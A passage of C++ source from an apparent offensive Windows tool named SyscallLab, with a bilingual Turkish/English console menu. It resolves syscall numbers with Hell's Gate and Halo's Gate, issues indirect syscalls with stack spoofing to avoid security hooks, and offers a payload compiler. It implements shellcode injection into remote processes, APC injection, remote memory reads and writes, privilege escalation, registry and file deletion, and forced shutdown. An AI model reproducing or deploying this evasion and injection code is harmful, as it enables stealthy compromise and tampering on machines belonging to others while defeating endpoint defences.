    std::cout << "\n╔══════════════════════════════════════════════════════╗\n";
    std::cout << "║  " << std::left << std::setw(51) << title << "║\n";
    std::cout << "╚══════════════════════════════════════════════════════╝\n";
}

int Menu::Run(bool isTurkish) {
    m_tr = isTurkish;
    while (true) {
        ShowHeader(T("SyscallLab — Interaktif Syscall Builder", "SyscallLab — Interactive Syscall Builder"));
        const auto& s = SyscallResolver::Instance().GetStats();
        std::cout << T("  Cozulen: ", "  Resolved: ") << s.hellsGateHits << " Hell's + " << s.halosGateHits << " Halo's / " << s.totalNtExports << "\n";
        std::cout << T("  Kuyrukta: ", "  In Queue: ") << m_queue.size() << "\n";
        std::cout << T("  Spoofer : ", "  Spoofer : ") << (StackSpoofer::IsReady() ? "HAZIR" : "HAYIR") << "\n\n";

        std::cout << T("  [1] Kontrol Paneli     [2] API Tarayici\n",
                       "  [1] Dashboard          [2] API Browser\n");
        std::cout << T("  [3] Cagri Ekle         [4] Kuyrugu Goster\n",
                       "  [3] Add Call           [4] View Queue\n");
        std::cout << T("  [5] Calistir — Indirect  [6] Calistir — CET-Enum\n",
                       "  [5] Execute — Indirect [6] Execute — CET-Enum\n");
        std::cout << T("  [7] Calistir — Spoof   [8] Kuyrugu Temizle\n",
                       "  [7] Execute — Spoof    [8] Clear Queue\n");
        std::cout << T("  [9] Prefix Yardimi    [10] EYLEM MOTORU\n",
                       "  [9] Prefix Help        [10] ACTION ENGINE\n");
        std::cout << T("  [11] EXE'YE DERLE      [0] Cikis\n\n",
                       "  [11] COMPILE TO EXE    [0] Exit\n\n");

        std::string c = ReadLine(T("  Secim: ", "  Choice: "));
        if      (c == "0") break;
        else if (c == "1") PanelDashboard();
        else if (c == "2") PanelApiBrowser();
        else if (c == "3") PanelComposeCall();
        else if (c == "4") PanelQueueView();
        else if (c == "5") PanelExecute(0);
        else if (c == "6") PanelExecute(2);
        else if (c == "7") PanelExecute(1);
        else if (c == "8") PanelClearQueue();
        else if (c == "9") PanelPrefixHelp();
        else if (c == "10") SyscallLab::ActionEngine::ShowMenu(this);
        else if (c == "11") GeneratePayload();
    }
    return 0;
}

void Menu::PanelPrefixHelp() {
    ShowHeader("Prefix Yardimi");
    std::cout << "  auto              : 256 byte zeroed buffer\n";
    std::cout << "  cur               : GetCurrentProcess()\n";
    std::cout << "  fill:0x1000       : 8-byte value at new buffer\n";
    std::cout << "  cid:<pid>         : CLIENT_ID with UniqueProcess (dec/hex)\n";
    std::cout << "  ctid:<tid>        : CLIENT_ID with UniqueThread  (dec/hex)\n";
    std::cout << "  str:\"Hello\"       : UNICODE_STRING\n";
    std::cout << "  ntpath:\"C:\\\\x\"   : UNICODE_STRING with \\??\\\n";
    std::cout << "  obj:\"C:\\\\x\"      : OBJECT_ATTRIBUTES (auto path resolution)\n";
    std::cout << "  arr:1,2,3         : ULONG_PTR array\n";
    std::cout << "  hex:DEADBEEF      : raw bytes\n";
    std::cout << "  0x...             : plain numeric\n";
    ReadLine("\n  [Enter]...");
}

void Menu::PanelDashboard() {
    ShowHeader("Kontrol Paneli");
    const auto& s = SyscallResolver::Instance().GetStats();
    std::cout << "  Toplam Nt*     : " << s.totalNtExports << "\n";
    std::cout << "  Hell's hits    : " << s.hellsGateHits  << "\n";
    std::cout << "  Halo's hits    : " << s.halosGateHits  << "\n";
    std::cout << "  Cozulemeyen    : " << s.unresolved     << "\n";
    std::cout << "  syscall;ret    : 0x" << std::hex << (ULONG_PTR)SyscallResolver::Instance().GetSyscallGadget() << std::dec << "\n";
    std::cout << "  StackSpoofer   : " << (StackSpoofer::IsReady() ? "HAZIR" : "HAYIR") << "\n";
    ReadLine("\n  [Enter]...");
}

bool Menu::FilterMatch(const std::string& name, const std::string& filter) {
    if (filter.empty()) return true;
    return toLower(name).find(toLower(filter)) != std::string::npos;
}

void Menu::PanelApiBrowser() {
    const auto& table = SyscallResolver::Instance().Table();
    std::vector<std::string> names;
    for (const auto& kv : table) names.push_back(kv.first);
    std::sort(names.begin(), names.end());

    std::string filter; size_t page = 0;
    const size_t PER_PAGE = 30;

    while (true) {
        ShowHeader("API Tarayici");
        std::cout << "  Toplam: " << names.size() << "\n\n";
        std::vector<std::string> f;
        for (const auto& n : names) if (FilterMatch(n, filter)) f.push_back(n);

        size_t total = f.size();
        size_t pages = (total + PER_PAGE - 1) / PER_PAGE; if (pages == 0) pages = 1;
        if (page >= pages) page = pages - 1;
        size_t start = page * PER_PAGE, end = (std::min)(start + PER_PAGE, total);

        for (size_t i = start; i < end; ++i) {
            const auto& e = table.at(f[i]);
            std::cout << "  " << std::setw(3) << (i + 1) << ". " << std::setw(42) << std::left << f[i]
                      << " SSN=0x" << std::hex << std::setw(4) << std::setfill('0') << e.ssn << std::dec
                      << std::setfill(' ') << (e.hooked ? "  [HOOK]" : "") << "\n";
        }
        std::cout << "\n  Sayfa " << (page + 1) << "/" << pages << "  · [n]next [p]prev [/]filter [c]clear [Enter]back\n";
        std::string c = ReadLine("  Islem: ");
        if (c.empty()) break;
        else if (c == "n") { if (page + 1 < pages) page++; }
        else if (c == "p") { if (page > 0) page--; }
        else if (c == "/") { filter = ReadLine("  Filtre: "); page = 0; }
        else if (c == "c") { filter.clear(); page = 0; }
    }
}

void Menu::PanelComposeCall() {
    ShowHeader("Yeni Cagri Ekle");
    std::cout << "  [1] Sablondan sec\n  [2] Ozel (herhangi bir Nt*)\n  [0] Iptal\n";
    std::string c = ReadLine("\n  Secim: ");
    if (c == "1") PanelAddFromTemplate();
    else if (c == "2") PanelAddCustom();
}

void Menu::PanelAddFromTemplate() {
    ShowHeader("Sablondan API Sec");
    for (size_t i = 0; i < m_apis.size(); ++i) {
        const auto& a = m_apis[i];
        DWORD ssn = SyscallResolver::Instance().Resolve(a.name);
        std::ostringstream ss; if (ssn) ss << "SSN=0x" << std::hex << ssn; else ss << "SSN=NONE";
        std::cout << "  [" << std::setw(2) << (i + 1) << "] " << std::setw(32) << std::left << a.name
                  << " (" << a.params.size() << " param, " << ss.str() << ")\n";
    }
    std::string c = ReadLine("\n  Secim: ");
    int idx = std::atoi(c.c_str());
    if (idx <= 0 || idx > (int)m_apis.size()) return;

    const ApiSpec& spec = m_apis[idx - 1];
    DWORD ssn = SyscallResolver::Instance().Resolve(spec.name);
    if (!ssn) { std::cout << "[!] SSN cozulemedi\n"; ReadLine("[Enter]..."); return; }

    ShowHeader(spec.name.c_str());
    QueuedEntry entry; entry.call.apiName = spec.name; entry.call.ssn = ssn;
    for (const auto& p : spec.params) {
        std::ostringstream prompt; prompt << "  " << p.name << " [" << p.hint << "]: ";
        std::string val = ReadLine(prompt.str().c_str()); if (val.empty()) val = "0";
        std::string desc; ULONG_PTR v = ParseValue(val, entry.allocations, desc);
        entry.call.rawInputs.push_back(val); entry.call.params.push_back(v); entry.call.parsedDesc.push_back(desc);
    }
    while (entry.call.params.size() < 11) { entry.call.params.push_back(0); entry.call.parsedDesc.push_back("0"); }
    entry.call.note = ReadLine("  Not: ");
    m_queue.push_back(std::move(entry));
    std::cout << "[+] Kuyruga eklendi (" << m_queue.size() << ". sirada)\n";
    ReadLine("  [Enter]...");
}

void Menu::PanelAddCustom() {
    ShowHeader("Ozel Nt* Fonksiyonu");
    std::string name = ReadLine("  API adi: ");
    if (name.empty()) return;
    DWORD ssn = SyscallResolver::Instance().Resolve(name);
    if (!ssn) { std::cout << "[!] Bulunamadi\n"; ReadLine("[Enter]..."); return; }
    std::cout << "[+] SSN: 0x" << std::hex << ssn << std::dec << "\n";
    std::string nStr = ReadLine("  Parametre sayisi (0-11): ");
    int nParams = std::atoi(nStr.c_str());
    if (nParams < 0 || nParams > 11) { std::cout << "[!] Gecersiz\n"; ReadLine("[Enter]..."); return; }

    QueuedEntry entry; entry.call.apiName = name; entry.call.ssn = ssn;
    for (int i = 0; i < nParams; ++i) {
        std::ostringstream prompt; prompt << "  Param #" << i << ": ";
        std::string val = ReadLine(prompt.str().c_str()); if (val.empty()) val = "0";
        std::string desc; ULONG_PTR v = ParseValue(val, entry.allocations, desc);
        entry.call.rawInputs.push_back(val); entry.call.params.push_back(v); entry.call.parsedDesc.push_back(desc);
    }
    while (entry.call.params.size() < 11) { entry.call.params.push_back(0); entry.call.parsedDesc.push_back("0"); }
    entry.call.note = ReadLine("  Not: ");
    m_queue.push_back(std::move(entry));
    std::cout << "[+] Kuyruga eklendi (" << m_queue.size() << ". sirada)\n";
    ReadLine("  [Enter]...");
}

void Menu::ShowQueueTable() {
    if (m_queue.empty()) { std::cout << "  (Kuyruk bos)\n"; return; }
    for (size_t i = 0; i < m_queue.size(); ++i) {
        const auto& e = m_queue[i];
        std::cout << "  [" << (i + 1) << "] " << e.call.apiName << " (SSN=0x" << std::hex << e.call.ssn << std::dec << ")\n";
        for (size_t j = 0; j < e.call.rawInputs.size(); ++j)
            std::cout << "        param[" << j << "] = " << e.call.rawInputs[j]
                      << "  (" << (j < e.call.parsedDesc.size() ? e.call.parsedDesc[j] : "?") << ")\n";
        if (!e.call.note.empty()) std::cout << "        not: " << e.call.note << "\n";
    }
}

void Menu::DumpBuffer(PVOID buf, const char* label) {
    if (!buf) return;
    std::cout << "        " << buf << " " << label << " : ";
    BYTE* p = (BYTE*)buf;
    for (int k = 0; k < 16; ++k) { char hex[4]; std::snprintf(hex, sizeof(hex), "%02X ", p[k]); std::cout << hex; }
    std::cout << "\n";
}

void Menu::PanelQueueView() {
    ShowHeader("Cagri Kuyrugu");
    ShowQueueTable();
    if (!m_queue.empty()) {
        std::cout << "\n  [d] Sil  [y] Yukari  [a] Asagi  [Enter] Don\n";
        std::string c = ReadLine("  Islem: ");
        if (toLower(c) == "d") {
            std::string n = ReadLine("  Silinecek no: "); int idx = std::atoi(n.c_str());
            if (idx >= 1 && idx <= (int)m_queue.size()) { FreeQueuedEntry(m_queue[idx - 1]); m_queue.erase(m_queue.begin() + (idx - 1)); }
        } else if (toLower(c) == "y") {
            std::string n = ReadLine("  Yukari tasi: "); int idx = std::atoi(n.c_str());
            if (idx >= 2 && idx <= (int)m_queue.size()) std::swap(m_queue[idx - 1], m_queue[idx - 2]);
        } else if (toLower(c) == "a") {
            std::string n = ReadLine("  Asagi tasi: "); int idx = std::atoi(n.c_str());
            if (idx >= 1 && idx < (int)m_queue.size()) std::swap(m_queue[idx - 1], m_queue[idx]);
        }
    } else ReadLine("  [Enter]...");
}

// ============================================================
// PanelExecute — TÜM CUSTOM_* handler'ları
// ============================================================
void Menu::PanelExecute(int mode) {
    const char* modeName = mode == 0 ? "Indirect" : mode == 1 ? "Stack Spoofing" : "CET-Enum";
    ShowHeader((std::string("Calistir — ") + modeName).c_str());

    if (m_queue.empty()) { std::cout << "  [!] Kuyruk bos\n"; ReadLine("[Enter]..."); return; }
    if (mode == 1 && !StackSpoofer::IsReady()) { std::cout << "  [!] StackSpoofer hazir degil\n"; ReadLine("[Enter]..."); return; }

    ShowQueueTable();
    std::string c = ReadLine("\n  Onayla? (e/h): ");
    if (toLower(c) != "e" && toLower(c) != "y") return;

    PVOID gadget = SyscallResolver::Instance().GetSyscallGadget();
    auto R = [&](const char* name) { return SyscallResolver::Instance().Resolve(name); };
    auto In = [&](const char* name, DWORD n,
                  ULONG_PTR a0=0, ULONG_PTR a1=0, ULONG_PTR a2=0, ULONG_PTR a3=0,
                  ULONG_PTR a4=0, ULONG_PTR a5=0, ULONG_PTR a6=0, ULONG_PTR a7=0,
                  ULONG_PTR a8=0, ULONG_PTR a9=0, ULONG_PTR a10=0) -> NTSTATUS {
        return IndirectSyscall::Invoke(R(name), gadget, n, a0,a1,a2,a3,a4,a5,a6,a7,a8,a9,a10);
    };

    for (size_t i = 0; i < m_queue.size(); ++i) {
        auto& e = m_queue[i];
        const auto& raw = e.call.rawInputs;
        auto RV = [&](size_t k) -> std::string { return k < raw.size() ? raw[k] : ""; };
        std::cout << "\n  [" << (i + 1) << "/" << m_queue.size() << "] " << e.call.apiName << "...\n";

        NTSTATUS st = 0;

        // ---------------- CUSTOM_CREATE_PROCESS ----------------
        if (e.call.apiName == "CUSTOM_CREATE_PROCESS") {
            if (raw.empty()) { std::cout << "      [!] path yok\n"; continue; }
            std::wstring wPath = StripQuotes(ToWideUtf8(raw[0]));
            UNICODE_STRING uPath, uCmd;
            uPath.Buffer = (PWSTR)wPath.c_str();
            uPath.Length = uPath.MaximumLength = (USHORT)(wPath.length() * sizeof(wchar_t));
            uCmd = uPath;
            typedef NTSTATUS(NTAPI* pRtlCreateProcessParametersEx)(PRTL_USER_PROCESS_PARAMETERS*, PUNICODE_STRING, PUNICODE_STRING, PUNICODE_STRING, PUNICODE_STRING, PVOID, PUNICODE_STRING, PUNICODE_STRING, PUNICODE_STRING, PUNICODE_STRING, ULONG);
            auto RtlCreateProcessParametersEx = (pRtlCreateProcessParametersEx)GetProcAddress(GetModuleHandleA("ntdll.dll"), "RtlCreateProcessParametersEx");
            PRTL_USER_PROCESS_PARAMETERS pParams = nullptr;
            if (RtlCreateProcessParametersEx) RtlCreateProcessParametersEx(&pParams, &uPath, nullptr, nullptr, &uCmd, nullptr, nullptr, nullptr, nullptr, nullptr, 0);
            if (!pParams) { std::cout << "      [!] RtlCreateProcessParametersEx basarisiz\n"; continue; }

            PS_CREATE_INFO ci = {}; ci.Size = sizeof(ci); ci.State = PsCreateInitialState;
            HANDLE hP = nullptr, hT = nullptr;
            st = In("NtCreateUserProcess", 11,
                (ULONG_PTR)&hP, (ULONG_PTR)&hT, (ULONG_PTR)PROCESS_ALL_ACCESS, (ULONG_PTR)THREAD_ALL_ACCESS,
                (ULONG_PTR)nullptr, (ULONG_PTR)nullptr, 0, 0, (ULONG_PTR)pParams, (ULONG_PTR)&ci, 0);
            typedef VOID(NTAPI* pRtlDestroyProcessParameters)(PRTL_USER_PROCESS_PARAMETERS);
            auto RtlDestroyProcessParameters = (pRtlDestroyProcessParameters)GetProcAddress(GetModuleHandleA("ntdll.dll"), "RtlDestroyProcessParameters");
            if (RtlDestroyProcessParameters) RtlDestroyProcessParameters(pParams);
            if (hP) CloseNt(gadget, hP);
            if (hT) CloseNt(gadget, hT);
        }
        // ---------------- CUSTOM_OPEN_PROCESS ----------------
        else if (e.call.apiName == "CUSTOM_OPEN_PROCESS") {
            DWORD pid = DecVal(RV(0));
            ACCESS_MASK acc = (ACCESS_MASK)HexVal(RV(1), PROCESS_ALL_ACCESS);
            HANDLE h = OpenProcHandle(gadget, pid, acc, &st);
            if (h) { std::cout << "      hProcess = 0x" << std::hex << (ULONG_PTR)h << std::dec << "\n"; CloseNt(gadget, h); }
        }
        // ---------------- CUSTOM_TERMINATE_PROCESS ----------------
        else if (e.call.apiName == "CUSTOM_TERMINATE_PROCESS") {
            DWORD pid = DecVal(RV(0));
            NTSTATUS code = (NTSTATUS)HexVal(RV(1), 0);
            HANDLE h = OpenProcHandle(gadget, pid, PROCESS_TERMINATE, &st);
            if (h) { st = In("NtTerminateProcess", 2, (ULONG_PTR)h, (ULONG_PTR)code); CloseNt(gadget, h); }
        }
        // ---------------- CUSTOM_SUSPEND_PROCESS / RESUME ----------------
        else if (e.call.apiName == "CUSTOM_SUSPEND_PROCESS" || e.call.apiName == "CUSTOM_RESUME_PROCESS") {
            DWORD pid = DecVal(RV(0));
            HANDLE h = OpenProcHandle(gadget, pid, PROCESS_SUSPEND_RESUME, &st);
            if (h) {
                const char* fn = (e.call.apiName == "CUSTOM_SUSPEND_PROCESS") ? "NtSuspendProcess" : "NtResumeProcess";
                st = In(fn, 1, (ULONG_PTR)h);
                CloseNt(gadget, h);
            }
        }
        // ---------------- CUSTOM_QUERY_PROCESS_INFO ----------------
        else if (e.call.apiName == "CUSTOM_QUERY_PROCESS_INFO") {
            DWORD pid = DecVal(RV(0));
            ULONG cls = (ULONG)HexVal(RV(1), 0);
            HANDLE h = OpenProcHandle(gadget, pid, PROCESS_QUERY_INFORMATION | PROCESS_VM_READ, &st);
            if (h) {
                BYTE buf[256] = {}; ULONG rl = 0;
                st = In("NtQueryInformationProcess", 5, (ULONG_PTR)h, (ULONG_PTR)cls,
                        (ULONG_PTR)buf, (ULONG_PTR)sizeof(buf), (ULONG_PTR)&rl);
                CloseNt(gadget, h);
            }
        }
        // ---------------- CUSTOM_SET_PROCESS_INFO ----------------
        else if (e.call.apiName == "CUSTOM_SET_PROCESS_INFO") {
            DWORD pid = DecVal(RV(0));
            ULONG cls = (ULONG)HexVal(RV(1), 0);
            std::vector<BYTE> data; ParseHexBytes(RV(2), data);
            if (data.empty()) { std::cout << "      [!] veri bos\n"; continue; }
            HANDLE h = OpenProcHandle(gadget, pid, PROCESS_SET_INFORMATION, &st);
            if (h) {
                st = In("NtSetInformationProcess", 4, (ULONG_PTR)h, (ULONG_PTR)cls,
                        (ULONG_PTR)data.data(), (ULONG_PTR)data.size());
                CloseNt(gadget, h);
            }
        }
        // ---------------- CUSTOM_DEBUG_PROCESS ----------------
        else if (e.call.apiName == "CUSTOM_DEBUG_PROCESS") {
            DWORD pid = DecVal(RV(0));
            EnablePriv(gadget, SE_DEBUG_PRIVILEGE);
            HANDLE h = OpenProcHandle(gadget, pid, PROCESS_ALL_ACCESS, &st);
            if (h) { st = In("NtDebugActiveProcess", 2, (ULONG_PTR)h, 0); CloseNt(gadget, h); }
        }
        // ---------------- CUSTOM_INJECT_SHELLCODE ----------------
        else if (e.call.apiName == "CUSTOM_INJECT_SHELLCODE") {
            if (raw.size() < 2) { std::cout << "      [!] pid/hex yok\n"; continue; }
            DWORD pid = (DWORD)std::strtoul(raw[0].c_str(), nullptr, 0);
            std::vector<BYTE> shellcode; ParseHexBytes(raw[1], shellcode);
            if (shellcode.empty()) { std::cout << "      [!] Hex yok\n"; continue; }
            HANDLE hProc = OpenProcHandle(gadget, pid,
                PROCESS_VM_OPERATION | PROCESS_VM_WRITE | PROCESS_VM_READ |
                PROCESS_CREATE_THREAD | PROCESS_QUERY_INFORMATION, &st);
            if (hProc) {
                PVOID base = nullptr; SIZE_T size = shellcode.size();
                st = In("NtAllocateVirtualMemory", 6,
                    (ULONG_PTR)hProc, (ULONG_PTR)&base, 0, (ULONG_PTR)&size,
                    MEM_COMMIT | MEM_RESERVE, PAGE_EXECUTE_READWRITE);
                if (st == 0) {
                    SIZE_T wr = 0;
                    st = In("NtWriteVirtualMemory", 5,
                        (ULONG_PTR)hProc, (ULONG_PTR)base,
                        (ULONG_PTR)shellcode.data(), (ULONG_PTR)shellcode.size(), (ULONG_PTR)&wr);
                    if (st == 0) {
                        HANDLE hThread = nullptr;
                        st = In("NtCreateThreadEx", 11,
                            (ULONG_PTR)&hThread, (ULONG_PTR)THREAD_ALL_ACCESS, 0,
                            (ULONG_PTR)hProc, (ULONG_PTR)base, 0, 0, 0, 0, 0, 0);
                        if (hThread) CloseNt(gadget, hThread);
                    }
                }
                CloseNt(gadget, hProc);
            }
        }
        // ---------------- CUSTOM_APC_INJECTION ----------------
        else if (e.call.apiName == "CUSTOM_APC_INJECTION") {
            DWORD tid = DecVal(RV(0));
            ULONG_PTR addr = HexVal(RV(1));
            if (!addr) { std::cout << "      [!] APC adresi 0\n"; continue; }
            HANDLE hThread = OpenThreadHandle(gadget, tid,
                THREAD_SET_CONTEXT | THREAD_GET_CONTEXT | THREAD_SUSPEND_RESUME, &st);
            if (hThread) {
                st = In("NtQueueApcThread", 5, (ULONG_PTR)hThread, addr, 0, 0, 0);
                CloseNt(gadget, hThread);
            }
        }
        // ---------------- CUSTOM_SUSPEND_THREAD / RESUME / ALERT_RESUME ----------------
        else if (e.call.apiName == "CUSTOM_SUSPEND_THREAD" ||
                 e.call.apiName == "CUSTOM_RESUME_THREAD"  ||
                 e.call.apiName == "CUSTOM_ALERT_RESUME_THREAD") {
            DWORD tid = DecVal(RV(0));
            HANDLE hThread = OpenThreadHandle(gadget, tid, THREAD_SUSPEND_RESUME, &st);
            if (hThread) {
                ULONG prev = 0;
                if (e.call.apiName == "CUSTOM_SUSPEND_THREAD")
                    st = In("NtSuspendThread", 2, (ULONG_PTR)hThread, (ULONG_PTR)&prev);
                else if (e.call.apiName == "CUSTOM_RESUME_THREAD")
                    st = In("NtResumeThread", 2, (ULONG_PTR)hThread, (ULONG_PTR)&prev);
                else
                    st = In("NtAlertResumeThread", 2, (ULONG_PTR)hThread, (ULONG_PTR)&prev);
                CloseNt(gadget, hThread);
            }
        }
        // ---------------- CUSTOM_GET_THREAD_CONTEXT / SET ----------------
        else if (e.call.apiName == "CUSTOM_GET_THREAD_CONTEXT" || e.call.apiName == "CUSTOM_SET_THREAD_CONTEXT") {
            DWORD tid = DecVal(RV(0));
            ACCESS_MASK acc = (e.call.apiName == "CUSTOM_GET_THREAD_CONTEXT") ? THREAD_GET_CONTEXT : THREAD_SET_CONTEXT;
            HANDLE hThread = OpenThreadHandle(gadget, tid, acc, &st);
            if (hThread) {
                CONTEXT ctx = {}; ctx.ContextFlags = CONTEXT_FULL;
                const char* fn = (e.call.apiName == "CUSTOM_GET_THREAD_CONTEXT") ? "NtGetContextThread" : "NtSetContextThread";
                st = In(fn, 2, (ULONG_PTR)hThread, (ULONG_PTR)&ctx);
                CloseNt(gadget, hThread);
            }
        }
        // ---------------- CUSTOM_ALLOC_MEM ----------------
        else if (e.call.apiName == "CUSTOM_ALLOC_MEM") {
            DWORD pid = DecVal(RV(0));
            SIZE_T sz = SizeVal(RV(1), 0x1000);
            ULONG prot = (ULONG)HexVal(RV(2), PAGE_READWRITE);
            HANDLE h = OpenProcHandle(gadget, pid,
                PROCESS_VM_OPERATION | PROCESS_VM_READ | PROCESS_VM_WRITE | PROCESS_QUERY_INFORMATION, &st);
            if (h) {
                PVOID base = nullptr; SIZE_T rs = sz;
                st = In("NtAllocateVirtualMemory", 6,
                    (ULONG_PTR)h, (ULONG_PTR)&base, 0, (ULONG_PTR)&rs,
                    MEM_COMMIT | MEM_RESERVE, prot);
                if (st == 0)
                    std::cout << "      base = 0x" << std::hex << (ULONG_PTR)base << " size = 0x" << sz << std::dec << "\n";
                CloseNt(gadget, h);
            }
        }
        // ---------------- CUSTOM_PROTECT_MEM ----------------
        else if (e.call.apiName == "CUSTOM_PROTECT_MEM") {
            DWORD pid = DecVal(RV(0));
            ULONG_PTR addr = HexVal(RV(1));
            SIZE_T sz = SizeVal(RV(2), 0x1000);
            ULONG prot = (ULONG)HexVal(RV(3), PAGE_READWRITE);
            HANDLE h = OpenProcHandle(gadget, pid,
                PROCESS_VM_OPERATION | PROCESS_QUERY_INFORMATION, &st);
            if (h) {
                ULONG old = 0;
                st = In("NtProtectVirtualMemory", 5,
                    (ULONG_PTR)h, (ULONG_PTR)&addr, (ULONG_PTR)&sz,
                    (ULONG_PTR)prot, (ULONG_PTR)&old);
                CloseNt(gadget, h);
            }
        }
        // ---------------- CUSTOM_READ_MEM ----------------
        else if (e.call.apiName == "CUSTOM_READ_MEM") {
            DWORD pid = DecVal(RV(0));
            ULONG_PTR addr = HexVal(RV(1));
            SIZE_T sz = SizeVal(RV(2), 0x100);
            std::vector<BYTE> buf(sz, 0);
            HANDLE h = OpenProcHandle(gadget, pid, PROCESS_VM_READ | PROCESS_QUERY_INFORMATION, &st);
            if (h) {
                SIZE_T br = 0;
                st = In("NtReadVirtualMemory", 5,
                    (ULONG_PTR)h, addr, (ULONG_PTR)buf.data(), (ULONG_PTR)sz, (ULONG_PTR)&br);
                if (st == 0) {
                    std::cout << "      okunan (" << br << "): ";
                    for (SIZE_T k = 0; k < br && k < 32; ++k) {
                        char hx[4]; std::snprintf(hx, sizeof(hx), "%02X ", buf[k]); std::cout << hx;
                    }
                    std::cout << "\n";
                }
                CloseNt(gadget, h);
            }
        }
        // ---------------- CUSTOM_WRITE_MEM ----------------
        else if (e.call.apiName == "CUSTOM_WRITE_MEM") {
            DWORD pid = DecVal(RV(0));
            ULONG_PTR addr = HexVal(RV(1));
            std::vector<BYTE> data; ParseHexBytes(RV(2), data);
            if (data.empty()) { std::cout << "      [!] veri bos\n"; continue; }
            HANDLE h = OpenProcHandle(gadget, pid,
                PROCESS_VM_WRITE | PROCESS_VM_OPERATION | PROCESS_QUERY_INFORMATION, &st);
            if (h) {
                SIZE_T bw = 0;
                st = In("NtWriteVirtualMemory", 5,
                    (ULONG_PTR)h, addr, (ULONG_PTR)data.data(),
                    (ULONG_PTR)data.size(), (ULONG_PTR)&bw);
                CloseNt(gadget, h);
            }
        }
        // ---------------- CUSTOM_QUERY_MEM ----------------
        else if (e.call.apiName == "CUSTOM_QUERY_MEM") {
            DWORD pid = DecVal(RV(0));
            ULONG_PTR addr = HexVal(RV(1));
            HANDLE h = OpenProcHandle(gadget, pid, PROCESS_QUERY_INFORMATION | PROCESS_VM_READ, &st);
            if (h) {
                BYTE buf[0x30] = {}; SIZE_T rl = 0;
                st = In("NtQueryVirtualMemory", 6,
                    (ULONG_PTR)h, addr, 0, (ULONG_PTR)buf, (ULONG_PTR)sizeof(buf), (ULONG_PTR)&rl);
                CloseNt(gadget, h);
            }
        }
        // ---------------- CUSTOM_DELETE_FILE ----------------
        else if (e.call.apiName == "CUSTOM_DELETE_FILE") {
            if (raw.empty()) { std::cout << "      [!] path yok\n"; continue; }
            std::wstring ntPath = BuildNtFilePath(StripQuotes(ToWideUtf8(raw[0])));
            UNICODE_STRING uPath;
            uPath.Buffer = (PWSTR)ntPath.c_str();
            uPath.Length = uPath.MaximumLength = (USHORT)(ntPath.length() * sizeof(wchar_t));
            OBJECT_ATTRIBUTES oa; InitializeObjectAttributes(&oa, &uPath, OBJ_CASE_INSENSITIVE, nullptr, nullptr);
            IO_STATUS_BLOCK iosb = {}; HANDLE hFile = nullptr;
            st = In("NtOpenFile", 6,
                (ULONG_PTR)&hFile, DELETE | SYNCHRONIZE, (ULONG_PTR)&oa, (ULONG_PTR)&iosb,
                (ULONG_PTR)(FILE_SHARE_READ | FILE_SHARE_WRITE | FILE_SHARE_DELETE),
                (ULONG_PTR)(FILE_NON_DIRECTORY_FILE | FILE_SYNCHRONOUS_IO_NONALERT));
            if (st == 0) {
                FILE_DISPOSITION_INFORMATION fdi = { TRUE };
                st = In("NtSetInformationFile", 5,
                    (ULONG_PTR)hFile, (ULONG_PTR)&iosb, (ULONG_PTR)&fdi,
                    (ULONG_PTR)sizeof(fdi), (ULONG_PTR)FILE_DISPOSITION_INFORMATION_CLASS);
                CloseNt(gadget, hFile);
            }
        }
        // ---------------- CUSTOM_DELETE_KEY ----------------
        else if (e.call.apiName == "CUSTOM_DELETE_KEY") {
            if (raw.empty()) { std::cout << "      [!] key yok\n"; continue; }
            std::wstring ntKey = BuildNtRegPath(StripQuotes(ToWideUtf8(raw[0])));
            UNICODE_STRING uKey;
            uKey.Buffer = (PWSTR)ntKey.c_str();
            uKey.Length = uKey.MaximumLength = (USHORT)(ntKey.length() * sizeof(wchar_t));
            OBJECT_ATTRIBUTES oa; InitializeObjectAttributes(&oa, &uKey, OBJ_CASE_INSENSITIVE, nullptr, nullptr);
            HANDLE hKey = nullptr;
            st = In("NtOpenKey", 3, (ULONG_PTR)&hKey, DELETE, (ULONG_PTR)&oa);
            if (st == 0) {
                st = In("NtDeleteKey", 1, (ULONG_PTR)hKey);
                CloseNt(gadget, hKey);
            }
        }
        // ---------------- CUSTOM_SET_VALUE_KEY ----------------
        else if (e.call.apiName == "CUSTOM_SET_VALUE_KEY") {
            if (raw.size() < 4) { std::cout << "      [!] eksik arg\n"; continue; }
            std::wstring ntKey = BuildNtRegPath(StripQuotes(ToWideUtf8(raw[0])));
            std::wstring wName = StripQuotes(ToWideUtf8(raw[1]));
            ULONG type = (ULONG)HexVal(raw[2], REG_SZ);
            std::vector<BYTE> data; ParseHexBytes(raw[3], data);
            if (data.empty()) { std::cout << "      [!] veri bos\n"; continue; }
            UNICODE_STRING uKey, uName;
            uKey.Buffer  = (PWSTR)ntKey.c_str();
            uKey.Length  = uKey.MaximumLength  = (USHORT)(ntKey.length() * sizeof(wchar_t));
            uName.Buffer = (PWSTR)wName.c_str();
            uName.Length = uName.MaximumLength = (USHORT)(wName.length() * sizeof(wchar_t));
            OBJECT_ATTRIBUTES oa; InitializeObjectAttributes(&oa, &uKey, OBJ_CASE_INSENSITIVE, nullptr, nullptr);
            HANDLE hKey = nullptr;
            st = In("NtOpenKey", 3, (ULONG_PTR)&hKey, KEY_SET_VALUE, (ULONG_PTR)&oa);
            if (st == 0) {
                st = In("NtSetValueKey", 6, (ULONG_PTR)hKey, (ULONG_PTR)&uName,
                        0, (ULONG_PTR)type, (ULONG_PTR)data.data(), (ULONG_PTR)data.size());
                CloseNt(gadget, hKey);
            }
        }
        // ---------------- CUSTOM_DEBUG_PRIVILEGE ----------------
        else if (e.call.apiName == "CUSTOM_DEBUG_PRIVILEGE") {
            EnablePriv(gadget, SE_DEBUG_PRIVILEGE); st = 0;
        }
        // ---------------- CUSTOM_CREATE_EVENT ----------------
        else if (e.call.apiName == "CUSTOM_CREATE_EVENT") {
            ULONG type = (ULONG)HexVal(RV(0), 1);
            ULONG init = (ULONG)HexVal(RV(1), 0);
            OBJECT_ATTRIBUTES oa; InitializeObjectAttributes(&oa, nullptr, 0, nullptr, nullptr);
            HANDLE hEvent = nullptr;
            st = In("NtCreateEvent", 5, (ULONG_PTR)&hEvent, (ULONG_PTR)EVENT_ALL_ACCESS,
                    (ULONG_PTR)&oa, (ULONG_PTR)type, (ULONG_PTR)init);
            if (hEvent) CloseNt(gadget, hEvent);
        }
        // ---------------- CUSTOM_SHUTDOWN ----------------
        else if (e.call.apiName == "CUSTOM_SHUTDOWN") {
            ULONG action = (ULONG)HexVal(RV(0), 2);
            EnablePriv(gadget, SE_SHUTDOWN_PRIVILEGE);
            st = In("NtShutdownSystem", 1, (ULONG_PTR)action);
        }
